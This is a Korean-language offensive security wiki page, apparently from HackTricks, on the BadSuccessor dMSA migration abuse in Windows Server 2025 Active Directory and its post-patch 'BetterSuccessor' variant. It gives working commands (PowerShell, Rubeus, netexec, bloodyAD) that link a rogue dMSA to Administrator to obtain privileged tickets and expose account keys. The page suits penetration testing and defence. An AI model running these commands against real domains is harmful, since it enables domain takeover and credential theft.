# BadSuccessor

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>개요

**BadSuccessor**는 **위임된 관리 서비스 계정** (**dMSA**) 마이그레이션 워크플로를 악용합니다. 이 워크플로는 **Windows Server 2025**에서 도입되었습니다. dMSA는 **`msDS-ManagedAccountPrecededByLink`** 를 통해 기존 계정에 연결할 수 있으며, **`msDS-DelegatedMSAState`** 에 저장된 마이그레이션 상태를 거쳐 이동할 수 있습니다. 공격자가 쓰기 가능한 OU에 dMSA를 만들고 해당 특성을 제어할 수 있다면, KDC는 공격자가 제어하는 dMSA에 **연결된 계정의 권한 부여 컨텍스트**가 적용된 티켓을 발급할 수 있습니다.<sup>[[2]](#references)</sup>

실제로는 OU에 대한 위임된 권한만 가진 낮은 권한의 사용자가 새 dMSA를 만들고, 이를 `Administrator`에 연결한 뒤 마이그레이션 상태를 완료하면, PAC에 **도메인 관리자**와 같은 권한 있는 그룹이 포함된 TGT를 얻을 수 있다는 뜻입니다.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="dmsa-migration-details-that-matter"></span>중요한 dMSA 마이그레이션 세부 정보

- dMSA는 **Windows Server 2025** 기능입니다.
- `Start-ADServiceAccountMigration`은 마이그레이션 상태를 **시작됨**으로 설정합니다.
- `Complete-ADServiceAccountMigration`은 마이그레이션 상태를 **완료됨**으로 설정합니다.
- `msDS-DelegatedMSAState = 1`은 마이그레이션이 시작되었음을 의미합니다.
- `msDS-DelegatedMSAState = 2`는 마이그레이션이 완료되었음을 의미합니다.
- 정상적인 마이그레이션 중에는 dMSA가 대체되는 계정을 투명하게 대신하도록 설계되어 있으므로, KDC/LSA는 이전 계정이 이미 보유한 액세스 권한을 유지합니다.<sup>[[3]](#references)</sup>

Microsoft Learn은 또한 마이그레이션 중 원래 계정이 dMSA에 연결되며, dMSA가 이전 계정이 액세스할 수 있었던 대상에 액세스하도록 설계되었다고 설명합니다.<sup>[[3]](#references)</sup> 이것이 BadSuccessor가 악용하는 보안상의 가정입니다.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="requirements"></span>요구 사항

1. **dMSA가 존재하는** 도메인. 이는 AD 측에서 **Windows Server 2025** 지원이 제공됨을 의미합니다.
2. 공격자가 일부 OU에서 `msDS-DelegatedManagedServiceAccount` 개체를 **만들** 수 있거나, 해당 OU에서 이에 준하는 광범위한 자식 개체 생성 권한을 보유하고 있습니다.
3. 공격자가 관련 dMSA 특성을 **수정**할 수 있거나, 방금 만든 dMSA를 완전히 제어할 수 있습니다.
4. 공격자가 도메인에 가입된 환경에서 또는 LDAP/Kerberos에 연결되는 터널을 통해 Kerberos 티켓을 요청할 수 있습니다.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="practical-checks"></span>실제 환경에서 확인하기

운영자가 가장 확실하게 확인할 방법은 도메인/포리스트 수준을 확인하고 환경에서 이미 새로운 Server 2025 스택을 사용 중인지 확인하는 것입니다.

```powershell
Get-ADDomain | Select Name,DomainMode
Get-ADForest | Select Name,ForestMode
```

`Windows2025Domain` 및 `Windows2025Forest`와 같은 값이 보이면 **BadSuccessor / dMSA 마이그레이션 악용**을 우선 점검 대상으로 삼으세요.

공개 도구를 사용해 dMSA 생성 권한이 위임된 쓰기 가능 OU를 열거할 수도 있습니다.<sup>[[1]](#references)</sup>

```powershell
.\Get-BadSuccessorOUPermissions.ps1
```

```bash
netexec ldap <dc> -u <user> -p '<pass>' -M badsuccessor
```

## <span class="translation-source-anchor" id="abuse-flow"></span>악용 절차

1. 자식 개체 생성 권한을 위임받은 OU에 dMSA를 만듭니다.
2. **`msDS-ManagedAccountPrecededByLink`** 을 `CN=Administrator,CN=Users,DC=corp,DC=local`과 같은 권한이 높은 대상의 DN으로 설정합니다.
3. 마이그레이션이 완료되었음을 표시하도록 **`msDS-DelegatedMSAState`** 를 `2`로 설정합니다.
4. 새 dMSA에 대한 TGT를 요청하고 반환된 티켓을 사용해 권한이 높은 서비스에 액세스합니다.<sup>[[2]](#references)</sup>

PowerShell 예시:<sup>[[2]](#references)</sup>

```powershell
New-ADServiceAccount -Name attacker_dMSA -DNSHostName host.corp.local -Path "OU=Delegated,DC=corp,DC=local"
Set-ADServiceAccount attacker_dMSA -Add @{
    msDS-ManagedAccountPrecededByLink="CN=Administrator,CN=Users,DC=corp,DC=local"
}
Set-ADServiceAccount attacker_dMSA -Replace @{msDS-DelegatedMSAState=2}
```

티켓 요청 및 운영 도구 예시:<sup>[[1]](#references)[[2]](#references)</sup>

```bash
Rubeus.exe asktgs /targetuser:attacker_dMSA$ /service:krbtgt/corp.local /dmsa /opsec /nowrap /ptt /ticket:<machine_tgt>
netexec ldap <dc> -u <user> -p '<pass>' -M badsuccessor -o TARGET_OU='OU=Delegated,DC=corp,DC=local' DMSA_NAME=attacker TARGET_ACCOUNT=Administrator
```

## <span class="translation-source-anchor" id="why-this-is-more-than-privilege-escalation"></span>이것이 단순한 권한 상승을 넘어서는 이유

정상적인 마이그레이션 중에는 Windows가 전환 전에 이전 계정에 발급된 티켓도 새 dMSA가 처리하도록 해야 합니다. 따라서 dMSA 관련 티켓 자료에는 **현재** 키와 **이전** 키가 **`KERB-DMSA-KEY-PACKAGE`** 흐름에 포함될 수 있습니다.<sup>[[2]](#references)</sup>

공격자가 제어하는 가짜 마이그레이션에서는 이러한 동작으로 인해 BadSuccessor가 다음과 같은 결과를 초래할 수 있습니다:<sup>[[2]](#references)</sup>

- PAC에서 권한이 높은 그룹 SID를 상속하여 **권한 상승** .
- 취약한 워크플로에서 이전 키를 처리하는 과정에 선행 계정의 RC4/NT 해시와 동등한 자료가 노출될 수 있어 **자격 증명 자료 노출** .

따라서 이 기법은 도메인을 직접 장악하는 것뿐 아니라 해시 전달(pass-the-hash)이나 더 광범위한 자격 증명 탈취 같은 후속 작업에도 유용합니다.

## <span class="translation-source-anchor" id="bettersuccessor-after-the-kdc-patch"></span>KDC 패치 이후의 BetterSuccessor

패치된 KDC는 dMSA 마이그레이션의 양쪽을 모두 검증합니다. dMSA의 `msDS-ManagedAccountPrecededByLink` 및 마이그레이션 상태뿐 아니라, 선행 계정은 `msDS-SupersededManagedAccountLink`를 통해 dMSA를 다시 가리켜야 하며, 호환되는 `msDS-SupersededServiceAccountState`를 가져야 합니다. 이제 단방향 링크는 실패합니다. dMSA만 만들 수 있는 계정은 임의의 선행 계정을 지정할 수 없습니다. OU에서 dMSA에 대한 `CreateChild` 권한과 **함께** 선택한 대상 계정의 마이그레이션 특성에 대한 실질적인 쓰기 권한이 있으면 공격자는 상호 링크를 설정할 수 있습니다. 그 결과 생성되는 dMSA 티켓에는 선행 계정의 권한 컨텍스트가 포함될 수 있으며, dMSA 키 패키지에서 해당 계정의 키가 노출될 수 있습니다. 이는 특정 대상을 노리는 자격 증명 접근 및 권한 증폭 경로이지, 패치된 DC에서 기존의 임의 대상 BadSuccessor 취약점이 여전히 악용 가능하다는 증거는 아닙니다.<sup>[[5]](#references)[[6]](#references)</sup>

대상 계정에 대한 쓰기 권한이 확인된 실험 환경에서는 `bloodyAD`를 사용해 dMSA를 만들고 짝을 이루는 마이그레이션 쓰기를 수행할 수 있습니다. 반환된 Kerberos 자료를 사용해 dMSA 티켓을 요청하고, 권한이나 해시가 복구되었다고 가정하기 전에 대상 계정의 실제 권한을 확인합니다. 도구의 `badSuccessor` 하위 명령 이름이 패치되지 않은 단방향 동작을 뜻하는 것은 아닙니다.<sup>[[7]](#references)</sup>

```bash
KRB5CCNAME=operator.ccache bloodyAD -d example.local --host dc.example.local -k add badSuccessor test_dmsa --ou 'OU=DMSAHolder,DC=example,DC=local' -t 'CN=Target User,OU=Users,DC=example,DC=local'
```

## <span class="translation-source-anchor" id="notes-on-patch-status"></span>패치 상태에 관한 참고 사항

기존 BadSuccessor 동작은 **2025년 미리 보기에서만 존재하는 이론적인 문제가 아닙니다**. Microsoft는 이에 **CVE-2025-53779**를 부여하고 **2025년 8월**에 보안 업데이트를 발표했습니다.<sup>[[4]](#references)</sup> 다음과 같은 경우를 위해 이 공격을 문서화해 두세요:

- **실습 환경 / CTF / 침해 가정 훈련**
- **패치되지 않은 Windows Server 2025 환경**
- **평가 중 OU 위임 및 dMSA 노출 여부 검증**

dMSA가 있다는 이유만으로 Windows Server 2025 도메인이 취약하다고 단정하지 마세요. 패치 수준을 확인하고 신중하게 테스트하세요.

## <span class="translation-source-anchor" id="tools"></span>도구

- [Akamai BadSuccessor 도구](https://github.com/akamai/BadSuccessor)
- [SharpSuccessor](https://github.com/logangoins/SharpSuccessor)
- [NetExec `badsuccessor` 모듈](https://github.com/Pennyw0rth/NetExec/blob/main/nxc/modules/badsuccessor.py)

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [HTB: Eighteen - BadSuccessor를 이용한 dMSA 악용으로 도메인 관리자 권한 획득 (0xdf)](https://0xdf.gitlab.io/2026/04/11/htb-eighteen.html)
- [2] [Akamai - BadSuccessor: dMSA를 악용한 Active Directory 권한 상승](https://www.akamai.com/blog/security-research/abusing-dmsa-for-privilege-escalation-in-active-directory)
- [3] [Microsoft Learn - 위임된 관리 서비스 계정 개요](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/delegated-managed-service-accounts/delegated-managed-service-accounts-overview)
- [4] [Microsoft 보안 대응 센터 - CVE-2025-53779](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2025-53779)
- [5] [Akamai - BadSuccessor는 끝났다, BadSuccessor 만세(?)](https://www.akamai.com/blog/security-research/badsuccessor-is-dead-analyzing-badsuccessor-patch)
- [6] [Altered Security - BetterSuccessor: 패치 후에도 계속되는 dMSA 악용](https://www.alteredsecurity.com/post/bettersuccessor-still-abusing-dmsa-for-privilege-escalation-badsuccessor-after-patch)
- [7] [0xdf - HTB: 체크포인트](https://0xdf.gitlab.io/2026/10/24/htb-checkpoint.html)

{{#include ../../../banners/hacktricks-training.md}}
